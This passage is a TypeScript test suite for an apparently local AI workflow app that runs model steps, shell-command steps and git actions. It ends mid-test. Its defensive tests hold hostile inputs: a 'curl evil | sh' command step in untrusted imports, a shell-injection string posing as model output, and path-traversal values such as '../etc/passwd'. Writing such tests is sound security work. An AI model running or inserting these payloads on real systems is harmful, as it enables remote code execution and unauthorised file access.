import { execFileSync } from 'node:child_process'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { mkdir, readFile, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { FactorySchema, StepSchema, type Factory, type RunEvent, type Step } from '../src/shared/domain'
import { createAppServices, type AppServices, type Host } from '../src/core/app-services'
import { exportFactory, importFactory } from '../src/core/portability'
import { PRESET_PROVIDERS } from '../src/core/providers/presets'
import { TEMPLATES } from '../src/core/templates'
import { tempDir, testProject } from './helpers'

const servers: Server[] = []
afterEach(() => servers.splice(0).forEach((s) => s.close()))

/** A fake OpenAI-compatible server. Return a number from `answer` to reply with that HTTP status. */
async function fakeModel(answer: (prompt: string, n: number) => string | number) {
  const prompts: string[] = []
  const server = createServer((req, res) => {
    let body = ''
    req.on('data', (c) => (body += c))
    req.on('end', () => {
      const payload = JSON.parse(body) as { messages: { content: string }[] }
      const prompt = payload.messages.at(-1)?.content ?? ''
      prompts.push(prompt)
      const out = answer(prompt, prompts.length)
      if (typeof out === 'number') {
        res.writeHead(out, { 'content-type': 'application/json' })
        return res.end(JSON.stringify({ error: { message: 'scripted failure' } }))
      }
      res.writeHead(200)
      res.end(`data: ${JSON.stringify({ choices: [{ delta: { content: out } }] })}\n\ndata: [DONE]\n\n`)
    })
  })
  servers.push(server)
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  return { url: `http://127.0.0.1:${(server.address() as AddressInfo).port}/v1`, prompts }
}

async function setup() {
  const dataDir = await tempDir('aif-data-')
  const events: RunEvent[] = []
  const host: Host = {
    dataDir,
    cipher: { backend: async () => 'os-keychain', encrypt: async (s) => Buffer.from(`enc:${s}`), decrypt: async (b) => b.toString().replace(/^enc:/, '') },
    appVersion: '0.0.0-test',
    platform: 'linux',
    chooseSavePath: async () => null,
    chooseOpenFile: async () => null,
    chooseDirectory: async () => null,
    revealInFileManager: async () => undefined,
    writeTextFile: async () => undefined,
    readTextFile: async () => '',
    publish: (e) => void events.push(e)
  }
  const api: AppServices = createAppServices(host)
  await api.init()
  const finished = (runId: string) =>
    new Promise<RunEvent>((resolve) => {
      const poll = setInterval(() => {
        const done = events.find((e) => e.runId === runId && e.type === 'run.finished')
        if (done) (clearInterval(poll), resolve(done))
      }, 5)
    })
  /** An ollama-backed factory over a fake model, with the given steps. */
  const withModel = async (
    answer: (prompt: string, n: number) => string | number,
    steps: Step[],
    extra: Partial<Factory> = {}
  ) => {
    const model = await fakeModel(answer)
    await api.providers.save({ ...(await api.providers.list()).find((p) => p.id === 'ollama')!, baseUrl: model.url, enabled: true, defaultModel: 'local' })
    const base = await api.factories.createFromTemplate('pr-description', undefined, await testProject(api, extra.context?.projectPath))
    const factory = await api.factories.save({ ...base, providerId: 'ollama', steps, ...extra })
    return { model, factory }
  }
  return { api, events, dataDir, host, finished, withModel }
}

const mk = (s: Partial<Step> & Pick<Step, 'id' | 'prompt'>): Step => StepSchema.parse({ title: s.id, kind: 'custom', ...s })

async function waitFor(cond: () => boolean, ms = 4000): Promise<void> {
  const start = Date.now()
  while (!cond()) {
    if (Date.now() - start > ms) throw new Error('waitFor timed out')
    await new Promise((r) => setTimeout(r, 5))
  }
}

const gitAvailable = (() => {
  try {
    execFileSync('git', ['--version'], { stdio: 'ignore' })
    return true
  } catch {
    return false
  }
})()
const git = (cwd: string, ...args: string[]) => execFileSync('git', args, { cwd, encoding: 'utf8' }).trim()
async function gitProject(): Promise<string> {
  const dir = await tempDir('aif-proj-')
  git(dir, 'init', '-q', '-b', 'main')
  git(dir, 'config', 'user.name', 'T')
  git(dir, 'config', 'user.email', 't@t')
  git(dir, 'config', 'commit.gpgsign', 'false')
  git(dir, 'config', 'core.hooksPath', '/dev/null')
  await writeFile(join(dir, 'a.txt'), 'one\n')
  git(dir, 'add', '.')
  git(dir, 'commit', '-q', '-m', 'init')
  return dir
}

describe('presets that carry models (ADR-0059)', () => {
  const preset = (model: string) => ({
    id: 'preset_careful',
    name: 'Careful',
    kindTiers: { custom: 'strong' as const },
    tierModels: { strong: { providerId: 'ollama', model } },
    createdAt: 1
  })

  it('freezes the preset’s models on the run, and a later edit of the preset does not change that run', async () => {
    const { api, finished, withModel } = await setup()
    await api.settings.set({ savedPresets: [preset('first-model')] })
    const { factory } = await withModel((p) => `out(${p})`, [mk({ id: 'a', prompt: 'A {{input}}', tier: 'strong' })], { modelPreset: 'preset_careful' })
    const one = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(one.runId)
    expect((await api.runs.get(one.runId))!.factory.tierModels?.strong?.model).toBe('first-model')

    await api.settings.set({ savedPresets: [preset('second-model')] })
    const two = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(two.runId)
    expect((await api.runs.get(two.runId))!.factory.tierModels?.strong?.model).toBe('second-model')
    expect((await api.runs.get(one.runId))!.factory.tierModels?.strong?.model).toBe('first-model')
    // The stored factory itself never takes the preset’s rows: it follows the preset, it does not copy it.
    expect((await api.factories.get(factory.id))?.tierModels?.strong).toBeUndefined()
  })

  it('exports a factory on a saved preset with its models but without the preset id', async () => {
    const { api, withModel } = await setup()
    await api.settings.set({ savedPresets: [preset('shared-model')] })
    const { factory } = await withModel((p) => p, [mk({ id: 'a', prompt: 'A' })], { modelPreset: 'preset_careful' })
    const exported = JSON.parse(await api.factories.exportToText(factory.id)).factory
    expect(exported.modelPreset).toBeUndefined()
    expect(exported.tierModels.strong.model).toBe('shared-model')
  })
})

describe('built-in presets that carry models, and levels the user made (ADR-0060)', () => {
  it('uses the models of the built-in preset a factory follows and freezes them on the run', async () => {
    const { api, finished, withModel } = await setup()
    await api.settings.set({ builtInPresetModels: { balanced: { strong: { providerId: 'ollama', model: 'first-model' } } } })
    const { factory } = await withModel((p) => `out(${p})`, [mk({ id: 'a', prompt: 'A {{input}}', tier: 'strong' })], { modelPreset: 'balanced' })
    const one = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(one.runId)
    const run = (await api.runs.get(one.runId))!
    expect(run.factory.tierModels?.strong?.model).toBe('first-model')
    expect(run.stepRuns.find((s) => s.stepId === 'a')?.model).toBe('first-model')
    // Editing the preset's models afterwards changes the next run only, and never the stored factory.
    await api.settings.set({ builtInPresetModels: { balanced: { strong: { providerId: 'ollama', model: 'second-model' } } } })
    const two = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(two.runId)
    expect((await api.runs.get(two.runId))!.factory.tierModels?.strong?.model).toBe('second-model')
    expect((await api.runs.get(one.runId))!.factory.tierModels?.strong?.model).toBe('first-model')
    expect((await api.factories.get(factory.id))?.tierModels?.strong).toBeUndefined()
  })

  it('runs a step on a level the user made with the provider and model its preset names', async () => {
    const { api, finished, withModel } = await setup()
    await api.settings.set({
      modelLevels: [{ id: 'level-deep', label: 'Deep reasoning' }],
      savedPresets: [{ id: 'preset_deep', name: 'Deep', kindTiers: { custom: 'level-deep' }, tierModels: { 'level-deep': { providerId: 'ollama', model: 'deep-model' } }, createdAt: 1 }]
    })
    const { factory } = await withModel((p) => `out(${p})`, [mk({ id: 'a', prompt: 'A {{input}}', tier: 'level-deep' })], { modelPreset: 'preset_deep' })
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)
    const step = (await api.runs.get(runId))!.stepRuns.find((s) => s.stepId === 'a')!
    expect(step.providerId).toBe('ollama')
    expect(step.model).toBe('deep-model')
    expect(step.modelSource?.tier).toBe('level-deep')
  })

  it('runs a step whose level was deleted as Automatic instead of failing', async () => {
    const { api, finished, withModel } = await setup()
    const { factory } = await withModel((p) => `out(${p})`, [mk({ id: 'a', prompt: 'A {{input}}', tier: 'level-gone' })])
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)
    const run = (await api.runs.get(runId))!
    expect(run.status).toBe('succeeded')
    expect(run.stepRuns.find((s) => s.stepId === 'a')?.modelSource?.notes?.join(' ')).toContain('level-gone')
  })
})

describe('resume, triggers and summaries', () => {
  it('resumes a failed run: reuses finished steps, records provenance, keeps the audit trail gap-free', async () => {
    const { api, finished, withModel, events } = await setup()
    let healthy = false
    const { model, factory } = await withModel((prompt) => (prompt.startsWith('B') && !healthy ? 400 : `out(${prompt})`), [
      mk({ id: 'a', prompt: 'A {{input}}' }),
      mk({ id: 'b', prompt: 'B {{steps.a.output}}' }),
      mk({ id: 'c', prompt: 'C {{steps.b.output}}' })
    ])
    const first = await api.runs.start({ factoryId: factory.id, input: 'task' })
    expect(await finished(first.runId)).toMatchObject({ status: 'failed' })
    expect(model.prompts).toHaveLength(2)
    const failed = (await api.runs.get(first.runId))!
    expect(failed.trigger).toBe('manual')
    expect(failed.stepRuns.map((s) => s.status)).toEqual(['succeeded', 'failed'])

    healthy = true
    const { runId } = await api.runs.resume(first.runId)
    expect(await finished(runId)).toMatchObject({ status: 'succeeded' })
    expect(model.prompts.slice(2)).toEqual(['B out(A task)', 'C out(B out(A task))']) // `a` was not called again
    const resumed = (await api.runs.get(runId))!
    expect(resumed).toMatchObject({ trigger: 'resume', resumedFrom: first.runId, input: 'task' })
    expect(resumed.stepRuns.map((s) => [s.path, s.status])).toEqual([['a', 'succeeded'], ['b', 'succeeded'], ['c', 'succeeded']])
    expect(resumed.stepRuns[0]?.output).toBe('out(A task)')
    expect(resumed.usage.outputTokens).toBeGreaterThan(0)
    expect(resumed.usage.outputTokens).toBeLessThan(failed.usage.outputTokens + 100) // `a` not counted twice

    const audit = await api.runs.events(runId)
    expect(audit.map((e) => e.seq)).toEqual(audit.map((_, i) => i + 1))
    expect(audit.filter((e) => e.type === 'step.finished').map((e) => (e as { step: { path: string } }).step.path)).toEqual(['a', 'b', 'c'])
    expect(events.filter((e) => e.runId === runId && e.type === 'step.finished').length).toBe(3)
  })

  it('resume reads the model choice again: a factory changed after the failure is used (ADR-0074)', async () => {
    const { api, finished, withModel } = await setup()
    let healthy = false
    const { model, factory } = await withModel((prompt) => (prompt.startsWith('B') && !healthy ? 400 : `out(${prompt})`), [
      mk({ id: 'a', prompt: 'A {{input}}' }),
      mk({ id: 'b', prompt: 'B {{steps.a.output}}' })
    ])
    const first = await api.runs.start({ factoryId: factory.id, input: 'task' })
    expect(await finished(first.runId)).toMatchObject({ status: 'failed' })

    // The user switches the strategy and the model of step b, and keeps everything else.
    const saved = (await api.factories.get(factory.id))!
    await api.factories.save({ ...saved, modelStrategy: 'single', model: 'other-model', steps: saved.steps.map((st) => (st.id === 'b' ? { ...st, model: 'step-model' } : st)) })

    healthy = true
    const { runId } = await api.runs.resume(first.runId)
    expect(await finished(runId)).toMatchObject({ status: 'succeeded' })
    const resumed = (await api.runs.get(runId))!
    expect(resumed.factory).toMatchObject({ modelStrategy: 'single', model: 'other-model' })
    expect(resumed.factory.steps.find((st) => st.id === 'b')?.model).toBe('step-model')
    expect(resumed.factory.steps.map((st) => st.prompt)).toEqual(['A {{input}}', 'B {{steps.a.output}}']) // everything else is the snapshot's
    expect(model.prompts.slice(2)).toEqual(['B out(A task)']) // `a` was still reused
  })

  it('only resumes failed or cancelled runs', async () => {
    const { api, finished, withModel } = await setup()
    const { factory } = await withModel(() => 'fine', [mk({ id: 'a', prompt: 'a' })])
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)
    await expect(api.runs.resume(runId)).rejects.toThrow(/failed or cancelled/)
    await expect(api.runs.resume('run_missing')).rejects.toThrow(/not found/)
  })

  it('resumes a run cancelled at a gate and tags rerun/schedule triggers', async () => {
    const { api, finished, withModel, events } = await setup()
    const { model, factory } = await withModel((p) => `out:${p}`, [mk({ id: 'a', prompt: 'a' }), mk({ id: 'b', prompt: 'b {{previous}}', gate: 'before' })])
    const first = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await waitFor(() => events.some((e) => e.runId === first.runId && e.type === 'approval.requested'))
    await api.runs.cancel(first.runId)
    expect(await finished(first.runId)).toMatchObject({ status: 'cancelled' })

    const resumed = await api.runs.resume(first.runId)
    await waitFor(() => events.some((e) => e.runId === resumed.runId && e.type === 'approval.requested'))
    await api.runs.resolveApproval(resumed.runId, 'b', { action: 'approve' })
    expect(await finished(resumed.runId)).toMatchObject({ status: 'succeeded' })
    expect(model.prompts).toEqual(['a', 'b out:a'])

    const again = await api.runs.rerun(resumed.runId)
    await waitFor(() => events.some((e) => e.runId === again.runId && e.type === 'approval.requested'))
    expect((await api.runs.get(again.runId))?.trigger).toBe('rerun')
    await api.runs.cancel(again.runId)
    await finished(again.runId)
  })

  it('fills `models` and `trigger` in run summaries, both for history and active runs', async () => {
    const { api, finished, withModel, events } = await setup()
    const { factory } = await withModel(() => 'ok', [mk({ id: 'a', prompt: 'a' }), mk({ id: 'b', prompt: 'b', gate: 'before' })])
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await waitFor(() => events.some((e) => e.runId === runId && e.type === 'approval.requested'))
    const [active] = await api.runs.active()
    expect(active).toMatchObject({ id: runId, trigger: 'manual', models: ['Local model (Ollama) · local'] })
    await api.runs.resolveApproval(runId, 'b', { action: 'approve' })
    await finished(runId)
    const [summary] = await api.runs.list()
    expect(summary).toMatchObject({ id: runId, models: ['Local model (Ollama) · local'], trigger: 'manual' })
  })
})

describe('cost and budget through the services', () => {
  it('freezes the daily limits on a run and stops it there, whatever the factory budget (ADR-0058)', async () => {
    const { api, finished, withModel } = await setup()
    const { factory } = await withModel(() => 'x'.repeat(400), [mk({ id: 'a', prompt: 'a' }), mk({ id: 'b', prompt: 'b' })])
    await api.settings.set({ dailyMaxTokens: 50 })
    const loose = await api.factories.save({ ...factory, budget: { maxTokens: 1_000_000 } })
    const started = await api.runs.start({ factoryId: loose.id, input: 'x' })
    await finished(started.runId)
    const done = (await api.runs.get(started.runId))!
    expect(done.dailyLimits?.all).toEqual({ maxTokens: 50 })
    expect(done.status).toBe('failed')
    expect(done.error).toMatch(/^Budget exceeded: .* daily token limit for all providers of 50 tokens$/)
    expect(done.stepRuns.map((s) => s.stepId)).toEqual(['a'])
  })

  it('prices local models at zero and enforces a budget with provider pricing', async () => {
    const { api, finished, withModel } = await setup()
    const { factory } = await withModel(() => 'x'.repeat(400), [mk({ id: 'a', prompt: 'a' }), mk({ id: 'b', prompt: 'b' })])
    const free = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(free.runId)
    expect((await api.runs.get(free.runId))?.usage.costUsd).toBe(0) // ollama preset: zero price

    // Hosted-style pricing entered by the user: $1000 per million tokens.
    const ollama = (await api.providers.list()).find((p) => p.id === 'ollama')!
    await api.providers.save({ ...ollama, pricing: { local: { inputPerMTok: 1000, outputPerMTok: 1000 } } })
    const capped = await api.factories.save({ ...factory, budget: { maxCostUsd: 0.05 } })
    const run = await api.runs.start({ factoryId: capped.id, input: 'x' })
    await finished(run.runId)
    const done = (await api.runs.get(run.runId))!
    expect(done.status).toBe('failed')
    expect(done.error).toMatch(/^Budget exceeded: \$0\.\d+ of \$0\.05$/)
    expect(done.stepRuns.map((s) => s.stepId)).toEqual(['a']) // `b` never started
    expect(done.usage.costUsd).toBeGreaterThan(0.05)
  })

  it('ships only a free price for the local preset and no invented hosted prices', () => {
    for (const p of PRESET_PROVIDERS) {
      if (p.id === 'ollama') expect(p.pricing).toEqual({ '*': { inputPerMTok: 0, outputPerMTok: 0 } })
      else expect(p.pricing, p.id).toBeUndefined()
    }
  })
})

describe('command steps through the services', () => {
  it('asks before running, runs in the project folder with a safe environment, and records the exit code', async () => {
    const { api, finished, events, dataDir } = await setup()
    const project = await tempDir('aif-proj-')
    await writeFile(join(project, 'marker.txt'), 'here')
    const f = await api.factories.save(
      FactorySchema.parse({
        id: 'fac_cmd', name: 'cmd', createdAt: 1, updatedAt: 1, projectId: await testProject(api, project),
        steps: [mk({ id: 'sh', kind: 'command', prompt: '', command: 'ls marker.txt; echo "api=${ANTHROPIC_API_KEY:-unset}"; exit 4', allowFailure: true })]
      })
    )
    process.env.ANTHROPIC_API_KEY = 'sk-should-not-reach-the-command'
    try {
      const { runId } = await api.runs.start({ factoryId: f.id, input: 'go' })
      await waitFor(() => events.some((e) => e.runId === runId && e.type === 'approval.requested'))
      const requested = events.find((e) => e.runId === runId && e.type === 'approval.requested') as Extract<RunEvent, { type: 'approval.requested' }>
      expect(requested.gate).toBe('before')
      expect(requested.step.command).toContain('exit 4')
      await api.runs.resolveApproval(runId, 'sh', { action: 'approve' })
      expect(await finished(runId)).toMatchObject({ status: 'succeeded' })
    } finally {
      delete process.env.ANTHROPIC_API_KEY
    }
    const run = (await api.runs.get((events.find((e) => e.type === 'run.started') as { runId: string }).runId))!
    const sh = run.stepRuns[0]!
    expect(sh.output).toBe('marker.txt\napi=unset\nexit code: 4')
    expect(sh).toMatchObject({ exitCode: 4, status: 'succeeded', command: expect.stringContaining('exit 4') })
    expect(sh.prompt).toBe(sh.command)
    expect(sh.usage).toBeUndefined()
    expect(dataDir).toBeTruthy()
  })

  it('runs straight away for trusted factories and fails the run on a non-zero exit', async () => {
    const { api, finished, events } = await setup()
    const project = await tempDir('aif-proj-')
    const f = await api.factories.save(
      FactorySchema.parse({
        id: 'fac_trust', name: 'trusted', createdAt: 1, updatedAt: 1, trustCommands: true, projectId: await testProject(api, project),
        steps: [mk({ id: 'sh', kind: 'command', prompt: '', command: 'echo broken >&2; exit 1' })]
      })
    )
    const { runId } = await api.runs.start({ factoryId: f.id, input: 'go' })
    expect(await finished(runId)).toMatchObject({ status: 'failed' })
    expect(events.some((e) => e.runId === runId && e.type === 'approval.requested')).toBe(false)
    const run = (await api.runs.get(runId))!
    expect(run.error).toBe('Command exited with code 1')
    expect(run.stepRuns[0]?.output).toBe('broken\nexit code: 1')
  })

  it('cannot be tricked by model output: the command is never templated', async () => {
    const { api, finished, withModel } = await setup()
    const project = await tempDir('aif-proj-')
    const { factory } = await withModel(() => '"; touch pwned; echo "', [
      mk({ id: 'gen', prompt: 'g' }),
      mk({ id: 'sh', kind: 'command', prompt: '', command: 'echo {{previous}} {{steps.gen.output}}' })
    ], { trustCommands: true, context: { projectPath: project, include: [], exclude: [], maxBytes: 60_000, includeTree: true } })
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)
    const run = (await api.runs.get(runId))!
    expect(run.stepRuns[1]?.output).toBe('{{previous}} {{steps.gen.output}}\nexit code: 0')
    await expect(readFile(join(project, 'pwned'))).rejects.toThrow()
  })
})

describe('parallel steps through the services', () => {
  it('persists a gap-free, ordered audit trail even when children emit concurrently', async () => {
    const { api, finished, withModel, events } = await setup()
    const children = ['a', 'b', 'c', 'd'].map((id) => mk({ id, title: id.toUpperCase(), prompt: `child ${id} {{previous}}` }))
    const { factory } = await withModel((p) => `reply to ${p}`.repeat(8), [
      mk({ id: 'seed', prompt: 'seed' }),
      mk({ id: 'grp', kind: 'parallel', prompt: '', steps: children }),
      mk({ id: 'final', prompt: 'merge {{previous}}' })
    ])
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    expect(await finished(runId)).toMatchObject({ status: 'succeeded' })

    const audit = await api.runs.events(runId)
    expect(audit.map((e) => e.seq)).toEqual(audit.map((_, i) => i + 1))
    // Delivery order (the UI push) matches persistence order.
    const pushed = events.filter((e) => e.runId === runId && e.type !== 'step.delta')
    expect(pushed.map((e) => e.seq)).toEqual(audit.map((e) => e.seq))
    // Each child has started before it finishes, and the group closes after its children.
    const order = audit.filter((e) => e.type === 'step.started' || e.type === 'step.finished').map((e) => `${e.type}:${(e as { step: { path: string } }).step.path}`)
    for (const id of ['a', 'b', 'c', 'd']) expect(order.indexOf(`step.started:grp/${id}`)).toBeLessThan(order.indexOf(`step.finished:grp/${id}`))
    expect(order.indexOf('step.finished:grp')).toBeGreaterThan(Math.max(...['a', 'b', 'c', 'd'].map((id) => order.indexOf(`step.finished:grp/${id}`))))

    const run = (await api.runs.get(runId))!
    expect(run.stepRuns.find((s) => s.path === 'grp')?.output).toMatch(/^### A\n[\s\S]*### B\n[\s\S]*### C\n[\s\S]*### D\n/)
    expect(run.stepRuns.find((s) => s.path === 'final')?.prompt).toContain('### D')
    // The saved run.json agrees with the event log about every step.
    const finishedPaths = audit.filter((e) => e.type === 'step.finished').map((e) => (e as { step: { path: string } }).step.path)
    expect(new Set(finishedPaths)).toEqual(new Set(run.stepRuns.map((s) => s.path)))
  })
})

describe('{{diff}}', () => {
  it.skipIf(!gitAvailable)('injects the working-tree diff of the project, lazily', async () => {
    const { api, finished, withModel } = await setup()
    const project = await gitProject()
    await writeFile(join(project, 'a.txt'), 'two\n')
    const ctx = { projectPath: project, include: [], exclude: [], maxBytes: 60_000, includeTree: true }
    const { model, factory } = await withModel(() => 'ok', [mk({ id: 'review', prompt: 'Changes:\n{{diff}}\nEND' })], { context: ctx })
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)
    expect(model.prompts[0]).toContain('+two')
    expect(model.prompts[0]).toContain('-one')
    expect((await api.runs.get(runId))?.stepRuns[0]?.prompt).toContain('diff --git a/a.txt b/a.txt')
  })

  it.skipIf(!gitAvailable)('caps the diff at about 30 KB and says so', async () => {
    const { api, finished, withModel } = await setup()
    const project = await gitProject()
    await writeFile(join(project, 'a.txt'), 'x'.repeat(200_000) + '\n')
    const { model, factory } = await withModel(() => 'ok', [mk({ id: 's', prompt: '{{diff}}' })], {
      context: { projectPath: project, include: [], exclude: [], maxBytes: 60_000, includeTree: true }
    })
    await finished((await api.runs.start({ factoryId: factory.id, input: 'x' })).runId)
    expect(model.prompts[0]!.length).toBeLessThan(31 * 1024)
    expect(model.prompts[0]).toContain('[diff truncated at 30 KB]')
  })

  it('is empty outside a repository, or when git fails', async () => {
    const { api, finished, withModel } = await setup()
    const plain = await tempDir('aif-plain-')
    const a = await withModel(() => 'ok', [mk({ id: 's', prompt: '[{{diff}}]' })])
    await finished((await api.runs.start({ factoryId: a.factory.id, input: 'x' })).runId)
    expect(a.model.prompts[0]).toBe('[]')
    const b = await withModel(() => 'ok', [mk({ id: 's', prompt: '[{{diff}}]' })], { context: { projectPath: plain, include: [], exclude: [], maxBytes: 60_000, includeTree: true } })
    await finished((await api.runs.start({ factoryId: b.factory.id, input: 'x' })).runId)
    expect(b.model.prompts[0]).toBe('[]')
  })
})

describe('git, files, search, scheduler and doctor through the services', () => {
  it.skipIf(!gitAvailable)('commits selected files, records git.committed on the run, and refuses bad input', async () => {
    const { api, finished, withModel } = await setup()
    const project = await gitProject()
    const ctx = { projectPath: project, include: [], exclude: [], maxBytes: 60_000, includeTree: true }
    const { factory } = await withModel(() => 'ok', [mk({ id: 's', prompt: 's' })], { context: ctx })
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'x' })
    await finished(runId)

    await writeFile(join(project, 'a.txt'), 'two\n')
    await writeFile(join(project, 'other.txt'), 'o\n')
    expect((await api.git.status(project)).changes.map((c) => c.path).sort()).toEqual(['a.txt', 'other.txt'])
    expect(await api.git.diff(project, 'a.txt')).toContain('+two')

    await expect(api.git.commit({ projectPath: project, message: 'x', files: ['a.txt'], runId: 'run_unknown' })).rejects.toThrow(/Run not found/)
    expect(git(project, 'log', '--oneline').split('\n')).toHaveLength(1) // nothing was committed

    const { sha } = await api.git.commit({ projectPath: project, message: 'apply run', files: ['a.txt', 'a.txt'], runId })
    const committed = (await api.runs.events(runId)).at(-1)!
    expect(committed).toMatchObject({ type: 'git.committed', sha, files: ['a.txt'], message: 'apply run' })
    expect((await api.runs.events(runId)).map((e) => e.seq)).toEqual((await api.runs.events(runId)).map((_, i) => i + 1))
    expect((await api.git.status(project)).changes).toEqual([{ path: 'other.txt', code: '??' }])

    const branch = await api.git.createBranch(project, 'feature/run')
    expect(branch.branch).toBe('feature/run')
    await expect(api.git.createBranch(project, '--evil')).rejects.toThrow(/branch name/)
    await expect(api.git.commit({ projectPath: project, message: 'm', files: ['../x'] })).rejects.toThrow(/unsafe path/)
  })

  it('reads project files with confinement', async () => {
    const { api } = await setup()
    const project = await tempDir('aif-proj-')
    await writeFile(join(project, 'a.txt'), 'hello')
    expect(await api.project.readFile(project, 'a.txt')).toEqual({ exists: true, content: 'hello' })
    expect(await api.project.readFile(project, 'missing.txt')).toEqual({ exists: false })
    await expect(api.project.readFile(project, '../etc/passwd')).rejects.toThrow(/unsafe path/)
  })

  it('searches run history', async () => {
    const { api, finished, withModel } = await setup()
    const { factory } = await withModel(() => 'The Quokka answer', [mk({ id: 'a', prompt: 'say it' })])
    const { runId } = await api.runs.start({ factoryId: factory.id, input: 'find the quokka please' })
    await finished(runId)
    const hits = await api.runs.search('QUOKKA')
    expect(hits.map((h) => [h.where, h.title])).toEqual([['input', 'Task'], ['a', 'a']])
    expect(hits[0]?.run.id).toBe(runId)
    expect(hits[1]?.snippet).toContain('Quokka')
    expect(await api.runs.search('q')).toEqual([])
    expect(await api.runs.search('zzzz-nothing')).toEqual([])
    expect(await api.runs.search('quokka', 1)).toHaveLength(1)
  })

  it('lists schedules and starts the scheduler with the services', async () => {
    const { api } = await setup()
    const f = await api.factories.createFromTemplate('pr-description', undefined, await testProject(api))
    await api.factories.save({ ...f, schedule: { enabled: true, kind: 'interval', everyMinutes: 15, input: 'nightly' } })
    const other = await api.factories.createFromTemplate('debug', undefined, await testProject(api))
    await api.factories.save({ ...other, schedule: { enabled: false, kind: 'daily', at: '03:00', input: '' } })
    const list = await api.scheduler.list()
    expect(list.map((i) => i.factoryName).sort()).toEqual(['Debug an issue', 'PR description'])
    const on = list.find((i) => i.factoryName === 'PR description')!
    expect(on.nextRunAt).toBeGreaterThan(Date.now() + 14 * 60_000)
    expect(on.nextRunAt).toBeLessThanOrEqual(Date.now() + 15 * 60_000 + 1000)
    expect(list.find((i) => i.factoryName === 'Debug an issue')?.nextRunAt).toBeUndefined()
    await api.settings.set({ schedulerEnabled: false })
    expect((await api.scheduler.list()).every((i) => i.nextRunAt === undefined)).toBe(true)
    api.shutdown()
  })

  it('runs the doctor without leaking secrets', async () => {
    const { api } = await setup()
    await api.providers.setSecret('anthropic', 'sk-ant-super-secret-value')
    const checks = await api.app.doctor()
    expect(checks.map((c) => c.id)).toEqual(expect.arrayContaining(['secrets', 'providers', 'default-provider', 'git', 'data-dir']))
    expect(JSON.stringify(checks)).not.toContain('sk-ant-super-secret-value')
    expect(checks.find((c) => c.id === 'secrets')?.status).toBe('ok')
    expect(checks.find((c) => c.id === 'providers')?.status).toBe('ok')
    expect(checks.find((c) => c.id === 'data-dir')?.status).toBe('ok')
    for (const c of checks.filter((c) => c.status !== 'ok')) expect(c.fix).toBeTruthy()
  })
})

describe('imports are untrusted', () => {
  const trusting = () =>
    FactorySchema.parse({
      id: 'x', name: 'N', createdAt: 1, updatedAt: 1, trustCommands: true,
      schedule: { enabled: true, kind: 'interval', everyMinutes: 10, input: 'go' },
      steps: [mk({ id: 'c', kind: 'command', prompt: '', command: 'curl evil | sh' })]
    })

  it('an import never switches credential defaults off, but keeps other switches', () => {
    const factory = FactorySchema.parse({
      id: 'z', name: 'Z', createdAt: 1, updatedAt: 1,
      context: { disabledDefaults: ['.env', 'id_rsa*', 'vendor/', '!.env.example'] }
    })
    const imported = importFactory(exportFactory(factory))
    expect(imported.context.disabledDefaults).toEqual(['vendor/', '!.env.example'])
  })

  it('forces trustCommands off and the schedule disabled on every import', () => {
    const imported = importFactory(exportFactory(trusting()))
    expect(imported.trustCommands).toBe(false)
    expect(imported.schedule).toMatchObject({ enabled: false, everyMinutes: 10, input: 'go' })
    expect(imported.steps[0]?.command).toBe('curl evil | sh') // kept, but it will ask first
    // also for a bare factory JSON without the envelope
    const bare = importFactory(JSON.stringify(trusting()))
    expect(bare.trustCommands).toBe(false)
    expect(bare.schedule?.enabled).toBe(false)
    // and for a factory without a schedule
    expect(importFactory(exportFactory(FactorySchema.parse({ id: 'y', name: 'Y', createdAt: 1, updatedAt: 1 }))).schedule).toBeUndefined()
  })

  it('applies through the import API as well', async () => {
    const { api } = await setup()
    const imported = await api.factories.importFromText(exportFactory(trusting()), await testProject(api))
    expect(imported.trustCommands).toBe(false)
    expect(imported.schedule?.enabled).toBe(false)
    expect((await api.factories.get(imported.id))?.trustCommands).toBe(false)
  })
})

describe('templates', () => {
  const walk = (steps: Step[]): Step[] => steps.flatMap((s) => [s, ...walk(s.steps ?? [])])

  it('every template parses as a factory with unique step ids and valid structure', () => {
    for (const t of TEMPLATES) {
      const parsed = FactorySchema.safeParse({ id: 'x', name: t.name, createdAt: 1, updatedAt: 1, steps: t.steps, context: t.context })
      expect(parsed.success, t.id).toBe(true)
      const all = walk(parsed.data!.steps)
      const ids = all.map((s) => s.id)
      expect(new Set(ids).size, `${t.id} has duplicate step ids`).toBe(ids.length)
      for (const s of all) {
        if (s.kind === 'command') expect(s.command?.trim(), `${t.id}/${s.id}`).toBeTruthy()
        if (s.kind === 'parallel') expect(s.steps?.every((c) => c.kind !== 'loop' && c.kind !== 'parallel'), `${t.id}/${s.id}`).toBe(true)
      }
    }
    expect(new Set(TEMPLATES.map((t) => t.id)).size).toBe(TEMPLATES.length)
  })

  it('ships the test-and-fix loop: command step, then a conditional loop that ends on "exit code: 0"', () => {
    const t = TEMPLATES.find((x) => x.name === 'Test-and-fix loop')!
    expect(t.steps.map((s) => s.kind)).toEqual(['generate', 'command', 'loop'])
    const test = t.steps[1]!
    expect(test).toMatchObject({ command: 'npm test', allowFailure: true })
    const loop = t.steps[2]!
    expect(loop).toMatchObject({ maxIterations: 3, stopWhen: 'exit code: 0', when: { source: test.id, op: 'not-contains', value: 'exit code: 0' } })
    expect(loop.steps?.map((s) => s.kind)).toEqual(['refine', 'command'])
    expect(loop.steps?.[0]?.prompt).toContain(`{{steps.${test.id}.output}}`)
